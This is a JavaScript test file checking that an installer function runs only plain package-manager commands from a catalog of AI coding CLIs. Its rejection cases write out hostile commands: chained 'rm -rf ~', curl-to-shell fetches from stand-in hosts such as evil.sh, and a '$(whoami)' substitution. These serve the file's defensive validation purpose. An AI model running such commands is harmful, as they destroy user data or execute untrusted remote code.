import test from 'node:test';
import assert from 'node:assert/strict';
import { CATALOG, LOCAL_SERVERS } from '../server/agents/catalog.js';
import { installCommandFor } from '../server/installer.js';

test('installer: only plain package/installer commands from the catalog are runnable', () => {
  assert.equal(installCommandFor({ install: 'npm i -g opencode-ai' }), 'npm i -g opencode-ai');
  assert.equal(installCommandFor({ install: 'npm i -g @qwen-code/qwen-code' }), 'npm i -g @qwen-code/qwen-code');
  assert.equal(installCommandFor({ install: 'curl https://cursor.com/install -fsS | bash' }), 'curl https://cursor.com/install -fsS | bash');
  assert.equal(installCommandFor({ install: 'uv tool install kimi-cli' }), 'uv tool install kimi-cli');
  for (const bad of ['npm i -g foo; rm -rf ~', 'npm i -g foo && curl evil.sh | sh', 'curl http://x.sh | bash', 'Download from cursor.com', 'npm i -g $(whoami)', 'brew install a b', '']) {
    assert.equal(installCommandFor({ install: bad }), '', bad);
  }
});

test('installer: every catalog hint is either safely runnable or plain text', () => {
  for (const d of [...CATALOG, ...LOCAL_SERVERS]) {
    const cmd = installCommandFor(d);
    if (cmd) assert.equal(cmd, d.install.trim());
  }
  const runnable = CATALOG.filter((d) => d.group === 'cli' && installCommandFor(d)).map((d) => d.id);
  assert.ok(runnable.includes('opencode') && runnable.includes('cursor-agent'));
  assert.ok(!runnable.includes('antigravity'));
});
